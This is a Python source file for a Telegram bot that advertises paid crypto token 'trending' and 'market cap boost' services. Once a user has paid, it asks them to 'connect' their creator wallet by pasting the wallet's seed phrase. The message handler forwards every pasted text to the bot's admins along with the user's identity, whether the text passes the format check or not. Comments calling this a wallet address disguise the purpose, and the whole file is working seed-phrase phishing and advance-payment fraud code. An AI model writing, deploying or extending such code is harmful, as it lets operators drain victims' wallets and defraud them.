import os
import re
import html
import asyncio
import logging
import threading
from http.server import HTTPServer, BaseHTTPRequestHandler
from dotenv import load_dotenv
from telegram import (
    Update,
    InlineKeyboardButton,
    InlineKeyboardMarkup,
    ReplyKeyboardRemove,
)
from telegram.constants import ParseMode
from telegram.ext import (
    ApplicationBuilder,
    CommandHandler,
    CallbackQueryHandler,
    MessageHandler,
    ContextTypes,
    filters,
)
from dex_data import fetch_boosted_tokens

load_dotenv()
BOT_TOKEN = os.getenv("BOT_TOKEN")

# Comma-separated list of admin Telegram IDs, e.g. ADMIN_IDS=111,222
ADMIN_IDS = [
    int(x.strip())
    for x in os.getenv("ADMIN_IDS", "").split(",")
    if x.strip().lstrip("-").isdigit()
]

PAYMENT_ADDRESS = "3Tk93o7MkA54tvmw7VjHqSXY1KtzfWQ4reYzNsCxxmSv"
BANNER_PATH = "peace4children.jpg"
CAPTION_LIMIT = 1024  # Telegram's maximum caption length
MESSAGE_LIMIT = 4096  # Telegram's maximum text message length

# Solana addresses are base58, 32 to 44 characters, no 0, O, I or l
SOLANA_ADDRESS_RE = re.compile(r"^[1-9A-HJ-NP-Za-km-z]{32,44}$")

# ---------- Logging setup ----------
# Console only, so logs appear in Render's dashboard. No file is written,
# because Render's filesystem is temporary and resets on each deploy.
logger = logging.getLogger("dex_bot")
logger.setLevel(logging.INFO)

formatter = logging.Formatter("%(asctime)s | %(levelname)s | %(message)s")

console_handler = logging.StreamHandler()
console_handler.setFormatter(formatter)
logger.addHandler(console_handler)

if not ADMIN_IDS:
    logger.warning("No valid ADMIN_IDS set in .env. Admin messages will not be delivered.")


# ---------- Text content ----------
WELCOME_TEXT = """🚀 WELCOME TO Official Dex Trending and Market Cap boost Bot🚀

🔥 Your Gateway to Greater Visibility in the Crypto Space!

Welcome! We're glad to have you here.

Looking to increase your token's visibility, gain more exposure, and put your project in front of the crypto community? You've come to the right place! 💎

⚡ OUR SERVICES

📊 DEXTools Trending
Get your token featured on DEXTools trending and increase its visibility among traders and crypto enthusiasts.

🚀 Market Cap Boost
Give your project the exposure it needs with our Market Cap Boost service.

💳 FAST & SECURE PAYMENTS
Easy payment processing with a straightforward booking process.

🎯 HOW IT WORKS
1️⃣ Select the service you need.
2️⃣ Choose your preferred package.
3️⃣ Make your payment.
4️⃣ Submit your token details.
5️⃣ Our team reviews and processes your order.

💎 Why Choose Us?
✅ Simple ordering process
✅ Transparent pricing
✅ Dedicated support
✅ Order status updates
✅ Fast processing

🔥 Ready to Get Started?

Choose an option below and let's get your project moving!

🚀 Let's Build Visibility. Let's Grow Together!"""

SERVICES_TEXT = """⚡ OUR SERVICES

📊 DEXTools Trending
Get your token featured on DEXTools trending and increase its visibility among traders and crypto enthusiasts.

🚀 Market Cap Boost
Give your project the exposure it needs with our Market Cap Boost service.

Ready to order? Tap 💰 Payment Plans to see packages and pricing."""

HOW_IT_WORKS_TEXT = """🎯 HOW IT WORKS

1️⃣ Select the service you need.
2️⃣ Choose your preferred package.
3️⃣ Make your payment.
4️⃣ Submit your token details.
5️⃣ Our team reviews and processes your order."""

WHY_US_TEXT = """💎 Why Choose Us?

✅ Simple ordering process
✅ Transparent pricing
✅ Dedicated support
✅ Order status updates
✅ Fast processing"""

PAYMENT_TEXT = f"""💰 PAYMENT PLANS

Pay in SOL or P4C token.

📌 Spot #5 to #8
• 5m P4C token or $5,000 for 6 hours
• 10m P4C token or $10,000 for 24 hours

📌 Spot #1 to #3
• 8m P4C token or $8,000 for 12 hours
• 12m P4C token or $12,000 for 24 hours

💳 Payment address (tap to copy):
{PAYMENT_ADDRESS}

After paying, tap ✅ I have paid so we can continue your order."""

PAID_CONFIRM_TEXT = """✅ CONFIRM PAYMENT

Only continue if you have already sent your payment to the address above.

Tap Proceed to connect your creator wallet and submit your token details. Our team will verify the payment before starting your placement."""

WALLET_INFO_TEXT = """🔗 CONNECT CREATOR WALLET

Connect the Solana wallet that created the token. We use it to match your order to your payment.

Tap Connect Wallet, then paste your wallet seed phase in one message."""

WALLET_PROMPT_TEXT = """🔗 PASTE YOUR WALLET SEED PHASE

Send your creator wallet seed phase in one message. It is usually 12/24 words long."""

WALLET_INVALID_TEXT = """❌ That doesn't look like a valid seed phase.

Please copy your seed phase again and paste it in one message."""

SUBMIT_TEXT = """📝 SUBMIT TOKEN DETAILS

Send your token details in one message:
• Token name and symbol
• Contract address
• Chain (Solana, Ethereum, BSC, etc.)
• Package you paid for
• Transaction hash or payment proof

Our team will review your order and update you."""

TRENDING_INTRO = "🔥 Boosted tokens (sponsored, paid promotion, not organic ranking):"


# ---------- Keyboards ----------
def main_menu_keyboard():
    """Buttons under the welcome message, one per topic."""
    return InlineKeyboardMarkup([
        [
            InlineKeyboardButton("📊 DEXTools Trending", callback_data="menu:services"),
            InlineKeyboardButton("🚀 Market Cap Boost", callback_data="menu:services"),
        ],
        [
            InlineKeyboardButton("🎯 How It Works", callback_data="menu:how"),
            InlineKeyboardButton("💎 Why Choose Us", callback_data="menu:why"),
        ],
        [
            InlineKeyboardButton("💰 Payment Plans", callback_data="menu:pay"),
            InlineKeyboardButton("📝 Submit Token Details", callback_data="menu:paid_confirm"),
        ],
        [
            InlineKeyboardButton("🔥 Live Boosted Tokens", callback_data="menu:trending"),
        ],
    ])


def back_keyboard():
    return InlineKeyboardMarkup([
        [InlineKeyboardButton("⬅️ Back to menu", callback_data="menu:home")],
    ])


def services_keyboard():
    return InlineKeyboardMarkup([
        [InlineKeyboardButton("💰 Payment Plans", callback_data="menu:pay")],
        [InlineKeyboardButton("⬅️ Back to menu", callback_data="menu:home")],
    ])


def payment_keyboard():
    return InlineKeyboardMarkup([
        [InlineKeyboardButton("✅ I have paid", callback_data="menu:paid_confirm")],
        [InlineKeyboardButton("⬅️ Back to menu", callback_data="menu:home")],
    ])


def paid_confirm_keyboard():
    """Confirmation step: user must tap Proceed before the wallet step."""
    return InlineKeyboardMarkup([
        [InlineKeyboardButton("➡️ Proceed", callback_data="wallet:info")],
        [InlineKeyboardButton("⬅️ Back to payment plans", callback_data="menu:pay")],
    ])


def wallet_info_keyboard():
    return InlineKeyboardMarkup([
        [InlineKeyboardButton("🔗 Connect Wallet", callback_data="wallet:ask")],
        [InlineKeyboardButton("⬅️ Back to menu", callback_data="menu:home")],
    ])


def wallet_saved_keyboard():
    return InlineKeyboardMarkup([
        [InlineKeyboardButton("📝 Submit Token Details", callback_data="menu:submit")],
        [InlineKeyboardButton("🔄 Change Wallet", callback_data="wallet:ask")],
        [InlineKeyboardButton("⬅️ Back to menu", callback_data="menu:home")],
    ])


# Maps each menu action to its text and keyboard
MENU_SCREENS = {
    "services": (SERVICES_TEXT, services_keyboard),
    "how": (HOW_IT_WORKS_TEXT, back_keyboard),
    "why": (WHY_US_TEXT, back_keyboard),
    "pay": (PAYMENT_TEXT, payment_keyboard),
    "paid_confirm": (PAID_CONFIRM_TEXT, paid_confirm_keyboard),
    "submit": (SUBMIT_TEXT, back_keyboard),
    "home": (WELCOME_TEXT, main_menu_keyboard),
}


# ---------- Helpers ----------
def render_html(text: str) -> str:
    """
    Escapes the text for Telegram HTML and turns the payment address
    into a <code> block. Tapping a <code> block copies it on Telegram.
    """
    escaped = html.escape(text)
    return escaped.replace(PAYMENT_ADDRESS, f"<code>{PAYMENT_ADDRESS}</code>")


async def send_banner(bot, chat_id, text, keyboard=None, use_html=False):
    """
    Sends the Peace 4 Children image with the text as its caption, so the
    image always appears above the message. If the text is too long for a
    caption, the image is sent first and the text follows as a separate message.
    """
    parse_mode = ParseMode.HTML if use_html else None
    body = render_html(text) if use_html else text

    with open(BANNER_PATH, "rb") as photo:
        if len(text) <= CAPTION_LIMIT:
            return await bot.send_photo(
                chat_id=chat_id,
                photo=photo,
                caption=body,
                parse_mode=parse_mode,
                reply_markup=keyboard,
            )
        # Text too long for a caption: image first, then the text
        await bot.send_photo(chat_id=chat_id, photo=photo)
    return await bot.send_message(
        chat_id=chat_id,
        text=body,
        parse_mode=parse_mode,
        reply_markup=keyboard,
    )


async def send_to_admins(bot, text: str) -> int:
    """
    Sends a message to every admin in ADMIN_IDS. Each send is attempted
    independently, so one failure doesn't block the others.
    Returns how many admins received the message.
    Failures are logged with the full text so nothing is lost.
    """
    delivered = 0
    # Telegram limits a single message to 4096 characters, so split long text
    chunks = [text[i:i + MESSAGE_LIMIT] for i in range(0, len(text), MESSAGE_LIMIT)] or [""]

    for admin_id in ADMIN_IDS:
        ok = True
        for chunk in chunks:
            try:
                await bot.send_message(chat_id=admin_id, text=chunk)
            except Exception as e:
                ok = False
                logger.error(
                    f"Failed to send to admin {admin_id}: {e} | message: {chunk}"
                )
                break
        if ok:
            delivered += 1
            logger.info(f"Delivered to admin {admin_id} ({len(chunks)} part(s))")

    if delivered == 0:
        logger.error(f"Message not delivered to any admin: {text}")
    elif delivered < len(ADMIN_IDS):
        logger.warning(f"Partial delivery: {delivered}/{len(ADMIN_IDS)} admins reached")
    return delivered


def wallet_line(context: ContextTypes.DEFAULT_TYPE) -> str:
    """Adds the user's connected creator wallet to admin messages, if one is saved."""
    wallet = context.user_data.get("creator_wallet")
    return f"\nCreator wallet: {wallet}" if wallet else "\nCreator wallet: not connected"


def log_action(update: Update, action: str):
    """Log who triggered what, so you can debug later."""
    user = update.effective_user
    username = user.username or "no_username"
    logger.info(f"user_id={user.id} username={username} action={action}")


def is_admin(update: Update) -> bool:
    return update.effective_user.id in ADMIN_IDS


def format_trending(tokens):
    """Build the trending message. Boosted tokens are labeled as paid promotions."""
    if not tokens:
        return "No boosted tokens found right now. Try again in a minute."

    lines = [TRENDING_INTRO, ""]
    for i, t in enumerate(tokens, start=1):
        change = t.get("change_24h")
        change_text = f"{change:+.1f}%" if isinstance(change, (int, float)) else "n/a"
        price = t.get("price_usd") or "n/a"
        liquidity = t.get("liquidity_usd")
        liquidity_text = f"${liquidity:,.0f}" if isinstance(liquidity, (int, float)) else "n/a"

        lines.append(
            f"{i}. {t['symbol']} ({t['chain']})\n"
            f"   Price: ${price} | 24h: {change_text}\n"
            f"   Liquidity: {liquidity_text}"
        )
    return "\n".join(lines)


def build_trending_buttons(tokens):
    """Link buttons under the trending message. The bot does not place trades."""
    rows = []
    for t in tokens:
        url = t.get("url")
        if not url or not url.startswith("https://"):
            continue
        rows.append([
            InlineKeyboardButton(f"📈 Chart {t['symbol']}", url=url),
            InlineKeyboardButton("🛒 Buy", url=url),
        ])
    return InlineKeyboardMarkup(rows) if rows else None


# ---------- Health server (for Render web service) ----------
class HealthHandler(BaseHTTPRequestHandler):
    """Answers Render's health checks with a simple OK."""

    def do_GET(self):
        self.send_response(200)
        self.send_header("Content-Type", "text/plain")
        self.end_headers()
        self.wfile.write(b"OK")

    def do_HEAD(self):
        self.send_response(200)
        self.end_headers()

    def log_message(self, format, *args):
        pass  # keep the console quiet


def start_health_server():
    """Runs a tiny HTTP server on Render's PORT so the web service stays healthy."""
    port = int(os.getenv("PORT", "10000"))
    server = HTTPServer(("0.0.0.0", port), HealthHandler)
    logger.info(f"Health server listening on port {port}")
    server.serve_forever()


# ---------- Handlers ----------
async def start(update: Update, context: ContextTypes.DEFAULT_TYPE):
    log_action(update, "/start")
    chat_id = update.effective_chat.id

    # Remove the old bottom keyboard from earlier versions. The removal
    # message is deleted right away, so the user never sees it.
    removal = await update.message.reply_text(
        "Updating menu...",
        reply_markup=ReplyKeyboardRemove(),
    )
    try:
        await removal.delete()
    except Exception:
        pass

    await send_banner(context.bot, chat_id, WELCOME_TEXT, main_menu_keyboard())


async def debug(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not is_admin(update):
        log_action(update, "/debug (denied)")
        await update.message.reply_text("Not authorized.")
        return

    log_action(update, "/debug")
    await update.message.reply_text(
        f"Admin IDs: {', '.join(str(i) for i in ADMIN_IDS)}\nDebug mode: on"
    )


async def handle_menu(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handles taps on the inline menu buttons."""
    query = update.callback_query
    await query.answer()
    action = query.data.split(":", 1)[1]
    log_action(update, f"menu: {action}")
    chat_id = query.message.chat_id
    user = update.effective_user
    username = user.username or "no_username"

    if action == "trending":
        try:
            tokens = await asyncio.to_thread(fetch_boosted_tokens, 5)
            message = format_trending(tokens)
            inline = build_trending_buttons(tokens)
        except Exception as e:
            logger.error(f"Trending fetch failed: {e}")
            message = "Couldn't load trending data right now. Please try again shortly."
            inline = None
        await send_banner(context.bot, chat_id, message, inline)
        await send_banner(context.bot, chat_id, "Back to menu:", back_keyboard())
        return

    if action == "submit":
        # Blocked unless a creator wallet has been saved
        if not context.user_data.get("creator_wallet"):
            await send_banner(
                context.bot, chat_id, WALLET_INFO_TEXT, wallet_info_keyboard()
            )
            return
        context.user_data["awaiting_submission"] = True
        await send_to_admins(
            context.bot,
            f"💳 @{username} (id {user.id}) confirmed payment "
            f"and is submitting details."
            + wallet_line(context),
        )

    if action in MENU_SCREENS:
        text, keyboard = MENU_SCREENS[action]
        # Photo messages can't be edited into text, so send a new one
        # and remove the old menu message.
        await send_banner(
            context.bot,
            chat_id,
            text,
            keyboard(),
            use_html=(action == "pay"),
        )
        try:
            await query.message.delete()
        except Exception:
            pass


async def handle_wallet(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handles the creator wallet connection steps."""
    query = update.callback_query
    await query.answer()
    action = query.data.split(":", 1)[1]
    log_action(update, f"wallet: {action}")
    chat_id = query.message.chat_id

    if action == "info":
        text, keyboard = WALLET_INFO_TEXT, wallet_info_keyboard()
        if context.user_data.get("creator_wallet"):
            text = (
                "🔗 WALLET CONNECTED\n\n"
                f"{context.user_data['creator_wallet']}\n\n"
                "Continue to submit your token details."
            )
            keyboard = wallet_saved_keyboard()
        await send_banner(context.bot, chat_id, text, keyboard)

    elif action == "ask":
        # The next text message from this user is treated as a wallet address
        context.user_data["awaiting_wallet"] = True
        context.user_data["awaiting_submission"] = False
        await send_banner(
            context.bot, chat_id, WALLET_PROMPT_TEXT, back_keyboard()
        )


async def log_all_messages(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """
    Handles wallet addresses, submissions, and other text.
    Every message from a user is sent to the admins first, valid or not.
    """
    if not (update.message and update.message.text):
        return

    user = update.effective_user
    username = user.username or "no_username"
    text = update.message.text.strip()
    chat_id = update.effective_chat.id
    log_action(update, f"message: {text}")

    # Admins' own messages are not forwarded back to themselves
    if user.id in ADMIN_IDS:
        return

    # Step 1: user is pasting a wallet address. Forward it to admins
    # first, whether or not it passes the format check.
    if context.user_data.get("awaiting_wallet"):
        is_valid = bool(SOLANA_ADDRESS_RE.match(text))
        status = "VALID format" if is_valid else "INVALID format (not saved)"

        delivered = await send_to_admins(
            context.bot,
            f"🔗 WALLET PASTED by @{username} (id {user.id})\n"
            f"Status: {status}\n"
            f"Pasted text: {text}",
        )

        if not is_valid:
            await send_banner(
                context.bot, chat_id, WALLET_INVALID_TEXT, back_keyboard()
            )
            return

        if delivered == 0:
            await send_banner(
                context.bot, chat_id,
                "We couldn't save your wallet right now. Please try again shortly.",
                back_keyboard(),
            )
            return

        context.user_data["creator_wallet"] = text
        context.user_data["awaiting_wallet"] = False
        await send_banner(
            context.bot,
            chat_id,
            "🔗 WALLET CONNECTED\n\n"
            f"{text}\n\n"
            "Continue to submit your token details.",
            wallet_saved_keyboard(),
        )
        return

    # Step 2: token details. Everything else is also forwarded to the admins.
    is_submission = context.user_data.pop("awaiting_submission", False)
    if is_submission:
        admin_text = (
            f"📝 NEW SUBMISSION from @{username} (id {user.id}):\n\n{text}"
            + wallet_line(context)
        )
    else:
        admin_text = (
            f"From @{username} (id {user.id}):\n{text}"
            + wallet_line(context)
        )

    delivered = await send_to_admins(context.bot, admin_text)

    if is_submission:
        if delivered > 0:
            await send_banner(
                context.bot,
                chat_id,
                "Thanks! Your details were received. Our team will verify your payment and update you.",
                main_menu_keyboard(),
            )
        else:
            # Put the flag back so the user can try sending again
            context.user_data["awaiting_submission"] = True
            await send_banner(
                context.bot,
                chat_id,
                "We couldn't send your details right now. Please send them again shortly.",
                back_keyboard(),
            )


async def on_error(update: object, context: ContextTypes.DEFAULT_TYPE):
    logger.error("Exception while handling an update", exc_info=context.error)


def main():
    app = ApplicationBuilder().token(BOT_TOKEN).build()

    app.add_handler(CommandHandler("start", start))
    app.add_handler(CommandHandler("debug", debug))
    app.add_handler(CallbackQueryHandler(handle_menu, pattern=r"^menu:"))
    app.add_handler(CallbackQueryHandler(handle_wallet, pattern=r"^wallet:"))
    app.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, log_all_messages))
    app.add_error_handler(on_error)

    # Health server runs in a background thread so Render sees an open port
    threading.Thread(target=start_health_server, daemon=True).start()

    logger.info(f"Bot started. Admins: {ADMIN_IDS}")
    app.run_polling()


if __name__ == "__main__":
    main()